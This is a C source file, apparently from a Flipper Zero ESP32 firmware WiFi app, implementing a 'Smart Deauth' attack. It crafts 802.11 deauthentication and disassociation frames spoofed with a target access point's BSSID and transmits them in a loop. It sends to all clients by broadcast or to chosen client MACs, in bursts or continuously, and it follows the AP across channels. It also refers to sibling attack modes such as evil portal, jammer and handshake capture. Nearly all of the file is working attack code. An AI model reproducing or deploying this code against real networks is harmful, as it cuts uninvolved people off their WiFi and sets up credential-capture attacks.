#include "wlan_smart_deauth.h"
#include "wlan_app.h"
#include "wlan_hal.h"
#include "wlan_netcut.h"
#include "wlan_passwords.h"

#include <esp_log.h>
#include <esp_timer.h>
#include <esp_wifi.h>
#include <esp_heap_caps.h>
#include <furi_hal_memory.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <stdlib.h>
#include <string.h>

/*
 * Smart Deauth for the WiFi app.
 *
 * Ported from Sor3nt v2.0.0's Smart Deauth
 * (applications/main/wlan_app/scenes/scene_smart_deauth.c,
 *  https://github.com/Sor3nt/Flipper-Zero-ESP32-Port, GPL-3.0).
 * GPLv3 attribution retained.
 *
 * Uses the existing wlan_hal WiFi stack and its raw-deauth queue
 * (wlan_hal_send_raw → esp_wifi_80211_tx); no second WiFi stack is created.
 */

#define TAG "SmartDeauth"

#define SD_TASK_STACK_PSRAM_BYTES (4U * 1024U)
#define SD_TASK_STACK_INTERNAL_BYTES (4U * 1024U)
#define SD_TASK_PRIO        5

static const uint8_t sd_deauth_tmpl[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, /* RA */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* TA */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* BSSID */
    0x00, 0x00, 0x02, 0x00,             /* SeqCtl, reason */
};
static const uint8_t sd_broadcast_mac[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

typedef struct {
    uint8_t code;
    const char* name;
} SdReason;

static const SdReason sd_reasons[] = {
    {1, "Unspec"},
    {2, "PrevAuth"},
    {3, "LeaveBSS"},
    {4, "Inact"},
    {6, "Class2"},
    {7, "Class3"},
    {8, "Leave"},
    {15, "4WayTO"},
    {18, "BadIE"},
    {40, "NotAllow"},
};

static volatile bool s_running = false;
static volatile TaskHandle_t s_task = NULL;
static StackType_t* s_task_stack = NULL;
static size_t s_task_stack_bytes = 0;
static StaticTask_t* s_task_tcb = NULL;
static volatile uint32_t s_frames = 0;
static volatile uint8_t s_status = WlanSmartDeauthStatusIdle;

static uint8_t s_mode = WlanSmartDeauthModeBroadcast;
static uint8_t s_reason = 1;
static uint8_t s_timing = WlanSmartDeauthTimingBurst;
static uint8_t s_bssid[6];
static uint8_t s_channel = 0;
static uint8_t s_clients[WLAN_APP_MAX_DEAUTH_CLIENTS][6];
static uint8_t s_client_count = 0;

static bool s_restore_pending = false;
static WlanApRecord s_restore_ap;

static const SdReason* sd_reason(uint8_t index) {
    if(index >= wlan_smart_deauth_reason_count()) index = 0;
    return &sd_reasons[index];
}

uint8_t wlan_smart_deauth_reason_count(void) {
    return (uint8_t)(sizeof(sd_reasons) / sizeof(sd_reasons[0]));
}

uint8_t wlan_smart_deauth_reason_code(uint8_t index) {
    return sd_reason(index)->code;
}

const char* wlan_smart_deauth_reason_name(uint8_t index) {
    return sd_reason(index)->name;
}

const char* wlan_smart_deauth_mode_name(uint8_t mode) {
    return (mode == WlanSmartDeauthModeTargeted) ? "Targeted" : "Broadcast";
}

const char* wlan_smart_deauth_timing_name(uint8_t timing) {
    return (timing == WlanSmartDeauthTimingContinuous) ? "Continuous" : "Burst";
}

const char* wlan_smart_deauth_status_name(uint8_t status) {
    switch(status) {
    case WlanSmartDeauthStatusRunning:
        return "Running";
    case WlanSmartDeauthStatusBurstPause:
        return "Burst pause";
    case WlanSmartDeauthStatusCheckingAp:
        return "Checking AP...";
    case WlanSmartDeauthStatusWifiOff:
        return "WiFi is off";
    case WlanSmartDeauthStatusApGone:
        return "AP is gone";
    case WlanSmartDeauthStatusRadioBusy:
        return "Radio busy";
    case WlanSmartDeauthStatusNoClients:
        return "No clients selected";
    default:
        return "Stopped";
    }
}

static bool sd_bssid_valid(const uint8_t* bssid) {
    for(int i = 0; i < 6; ++i) {
        if(bssid[i]) return true;
    }
    return false;
}

static void sd_tx_pair(const uint8_t* ra, const uint8_t* ta, const uint8_t* bssid) {
    uint8_t f[26];
    memcpy(f, sd_deauth_tmpl, sizeof(f));
    memcpy(&f[4], ra, 6);
    memcpy(&f[10], ta, 6);
    memcpy(&f[16], bssid, 6);
    f[24] = s_reason;
    if(wlan_hal_send_raw(f, (uint16_t)sizeof(f))) s_frames++;
    f[0] = 0xa0; /* Disassoc */
    if(wlan_hal_send_raw(f, (uint16_t)sizeof(f))) s_frames++;
}

/* Scans the radio and checks that the selected target AP is still visible.
 * Updates s_channel if the AP moved to another channel. */
static bool sd_ap_present(void) {
    wifi_ap_record_t* recs = NULL;
    uint16_t count = 0;
    wlan_hal_scan(&recs, &count, WLAN_APP_MAX_APS);

    bool found = false;
    if(recs) {
        for(uint16_t i = 0; i < count; ++i) {
            if(memcmp(recs[i].bssid, s_bssid, 6) == 0) {
                found = true;
                if(recs[i].primary >= 1 && recs[i].primary <= 14) {
                    s_channel = recs[i].primary;
                }
                break;
            }
        }
        free(recs);
    }
    return found;
}

static void sd_task_fn(void* arg) {
    (void)arg;
    uint32_t next_check =
        (uint32_t)(esp_timer_get_time() / 1000) + WLAN_SMART_DEAUTH_VERIFY_MS;
    uint8_t burst_round = 0;

    while(s_running) {
        if(!wlan_hal_is_started()) {
            s_status = WlanSmartDeauthStatusWifiOff;
            s_running = false;
            break;
        }

        const uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
        if((int32_t)(now - next_check) >= 0) {
            s_status = WlanSmartDeauthStatusCheckingAp;
            wlan_hal_set_promiscuous(false, NULL);
            const bool present = sd_ap_present();
            if(!s_running) break;
            if(!present) {
                s_status = WlanSmartDeauthStatusApGone;
                s_running = false;
                break;
            }
            wlan_hal_set_channel(s_channel);
            wlan_hal_set_promiscuous(true, NULL);
            next_check =
                (uint32_t)(esp_timer_get_time() / 1000) + WLAN_SMART_DEAUTH_VERIFY_MS;
            s_status = WlanSmartDeauthStatusRunning;
        }

        if(s_mode == WlanSmartDeauthModeTargeted) {
            for(uint8_t i = 0; i < s_client_count && s_running; ++i) {
                /* AP -> STA and STA -> AP, like the existing unicast deauth. */
                sd_tx_pair(s_clients[i], s_bssid, s_bssid);
                sd_tx_pair(s_bssid, s_clients[i], s_bssid);
                vTaskDelay(pdMS_TO_TICKS(WLAN_SMART_DEAUTH_TX_GAP_MS));
            }
        } else {
            /* Broadcast in the name of the real BSSID (Sor3nt Smart Deauth). */
            sd_tx_pair(sd_broadcast_mac, s_bssid, s_bssid);
            vTaskDelay(pdMS_TO_TICKS(WLAN_SMART_DEAUTH_TX_GAP_MS));
        }

        if(s_timing == WlanSmartDeauthTimingBurst) {
            burst_round++;
            if(burst_round >= WLAN_SMART_DEAUTH_BURST_ROUNDS) {
                burst_round = 0;
                s_status = WlanSmartDeauthStatusBurstPause;
                for(uint32_t waited = 0;
                    waited < WLAN_SMART_DEAUTH_BURST_PAUSE_MS && s_running;
                    waited += 100) {
                    vTaskDelay(pdMS_TO_TICKS(100));
                }
                if(s_running) s_status = WlanSmartDeauthStatusRunning;
            }
        } else {
            s_status = WlanSmartDeauthStatusRunning;
        }
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

void wlan_smart_deauth_remember_connection(struct WlanApp* app) {
    if(!app || s_restore_pending) return;
    if(app->connected && app->connected_ap.ssid[0]) {
        s_restore_ap = app->connected_ap;
        s_restore_pending = true;
    }
}

void wlan_smart_deauth_restore_connection(void) {
    if(!s_restore_pending) return;
    s_restore_pending = false;
    if(s_restore_ap.ssid[0] == '\0') return;
    if(wlan_hal_is_connected()) return;

    if(!wlan_hal_is_started()) {
        if(!wlan_hal_start()) return;
    }

    char password[WLAN_APP_PASSWORD_MAX];
    password[0] = '\0';
    if(!s_restore_ap.is_open) {
        wlan_password_read(s_restore_ap.ssid, password, sizeof(password));
    }
    wlan_hal_connect(
        s_restore_ap.ssid, password, s_restore_ap.bssid, s_restore_ap.channel);
}

bool wlan_smart_deauth_start(struct WlanApp* app) {
    if(!app) return false;
    if(s_running && s_task) return true;
    if(s_task) {
        s_status = WlanSmartDeauthStatusRadioBusy;
        return false;
    }

    if(wlan_hal_beacon_spam_is_running() || wlan_hal_evil_portal_is_running() ||
       app->jammer.running || app->handshake_running || app->handshake_deauth_running ||
       (app->netcut && wlan_netcut_is_running(app->netcut))) {
        s_status = WlanSmartDeauthStatusRadioBusy;
        return false;
    }

    if(!wlan_hal_is_started()) {
        if(!wlan_hal_start()) {
            s_status = WlanSmartDeauthStatusWifiOff;
            return false;
        }
    }

    const WlanApRecord* target = NULL;
    if(app->target_ap.ssid[0] || sd_bssid_valid(app->target_ap.bssid)) {
        target = &app->target_ap;
    } else if(app->connected && app->connected_ap.ssid[0]) {
        target = &app->connected_ap;
    }
    if(!target) {
        s_status = WlanSmartDeauthStatusApGone;
        return false;
    }

    uint8_t mode = app->smart_deauth.mode;
    if(mode != WlanSmartDeauthModeTargeted) mode = WlanSmartDeauthModeBroadcast;
    uint8_t timing = app->smart_deauth.timing;
    if(timing != WlanSmartDeauthTimingContinuous) timing = WlanSmartDeauthTimingBurst;

    uint8_t client_macs[WLAN_APP_MAX_DEAUTH_CLIENTS][6];
    uint8_t clients = 0;
    if(mode == WlanSmartDeauthModeTargeted) {
        if(!wlan_app_picker_matches_current(app)) {
            s_status = WlanSmartDeauthStatusNoClients;
            return false;
        }
        for(uint8_t i = 0;
            i < app->deauth_client_count && clients < WLAN_APP_MAX_DEAUTH_CLIENTS;
            ++i) {
            if(app->deauth_clients[i].cut) {
                memcpy(client_macs[clients], app->deauth_clients[i].mac, 6);
                clients++;
            }
        }
        if(clients == 0) {
            s_status = WlanSmartDeauthStatusNoClients;
            return false;
        }
    }

    memcpy(s_bssid, target->bssid, 6);
    s_channel = target->channel;
    if(s_channel < 1 || s_channel > 14) s_channel = 1;
    s_mode = mode;
    s_timing = timing;
    s_reason = wlan_smart_deauth_reason_code(app->smart_deauth.reason_index);

    /* Remember the existing STA connection before Smart Deauth uses the radio. */
    wlan_smart_deauth_remember_connection(app);

    /* Verify the selected AP is still there before dropping the connection. */
    s_status = WlanSmartDeauthStatusCheckingAp;
    wlan_hal_set_promiscuous(false, NULL);
    if(!sd_ap_present()) {
        s_status = WlanSmartDeauthStatusApGone;
        return false;
    }

    /* No STA traffic on the target channel: stop any auto-reconnect first. */
    wlan_hal_disconnect();
    wlan_hal_set_channel(s_channel);
    wlan_hal_set_promiscuous(true, NULL);

    s_client_count = clients;
    if(clients > 0) memcpy(s_clients, client_macs, (size_t)6 * clients);
    s_frames = 0;
    s_running = true;
    s_status = WlanSmartDeauthStatusRunning;

    FuriHalPsramStatus psram_status = FuriHalPsramNoPsram;
    if(!s_task_stack) {
        bool stack_psram = false;
        size_t stack_actual = 0;
        s_task_stack = furi_hal_psram_alloc_gate(
            SD_TASK_STACK_PSRAM_BYTES,
            SD_TASK_STACK_INTERNAL_BYTES,
            &stack_psram,
            &stack_actual,
            &psram_status);
        s_task_stack_bytes = stack_actual;
    }
    if(!s_task_tcb) {
        s_task_tcb = heap_caps_malloc(sizeof(StaticTask_t), MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
    }
    if(!s_task_stack || !s_task_stack_bytes || !s_task_tcb) {
        s_running = false;
        s_task = NULL;
        s_status = WlanSmartDeauthStatusRadioBusy;
        if(s_task_stack) {
            furi_hal_psram_free(s_task_stack);
            s_task_stack = NULL;
            s_task_stack_bytes = 0;
        }
        if(s_task_tcb) {
            furi_hal_psram_free(s_task_tcb);
            s_task_tcb = NULL;
        }
        wlan_hal_set_promiscuous(false, NULL);
        return false;
    }
    s_task = xTaskCreateStaticPinnedToCore(
        sd_task_fn,
        "SmartDeauth",
        (uint32_t)(s_task_stack_bytes / sizeof(StackType_t)),
        NULL,
        SD_TASK_PRIO,
        s_task_stack,
        s_task_tcb,
        0);
    if(!s_task) {
        s_running = false;
        s_task = NULL;
        s_status = WlanSmartDeauthStatusRadioBusy;
        furi_hal_psram_free(s_task_stack);
        s_task_stack = NULL;
        s_task_stack_bytes = 0;
        furi_hal_psram_free(s_task_tcb);
        s_task_tcb = NULL;
        wlan_hal_set_promiscuous(false, NULL);
        return false;
    }

    ESP_LOGI(
        TAG,
        "started mode=%u timing=%u reason=%u ch=%u clients=%u",
        (unsigned)s_mode,
        (unsigned)s_timing,
        (unsigned)s_reason,
        (unsigned)s_channel,
        (unsigned)clients);
    return true;
}

void wlan_smart_deauth_stop(void) {
    if(!s_running && !s_task) {
        if(s_task_stack) {
            furi_hal_psram_free(s_task_stack);
            s_task_stack = NULL;
            s_task_stack_bytes = 0;
        }
        if(s_task_tcb) {
            furi_hal_psram_free(s_task_tcb);
            s_task_tcb = NULL;
        }
        return;
    }

    s_running = false;
    while(s_task) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    furi_delay_ms(20); // let the deleted task release its stack/TCB
    if(s_task_stack) {
        furi_hal_psram_free(s_task_stack);
        s_task_stack = NULL;
        s_task_stack_bytes = 0;
    }
    if(s_task_tcb) {
        furi_hal_psram_free(s_task_tcb);
        s_task_tcb = NULL;
    }
    wlan_hal_set_promiscuous(false, NULL);
    s_status = WlanSmartDeauthStatusIdle;
}

void wlan_smart_deauth_reset(void) {
    wlan_smart_deauth_stop();
    s_restore_pending = false;
    s_frames = 0;
    s_status = WlanSmartDeauthStatusIdle;
    s_channel = 0;
    s_client_count = 0;
}

bool wlan_smart_deauth_is_running(void) {
    return s_running;
}

uint32_t wlan_smart_deauth_frames(void) {
    return s_frames;
}

uint8_t wlan_smart_deauth_status(void) {
    return s_status;
}

uint8_t wlan_smart_deauth_channel(void) {
    return s_channel;
}
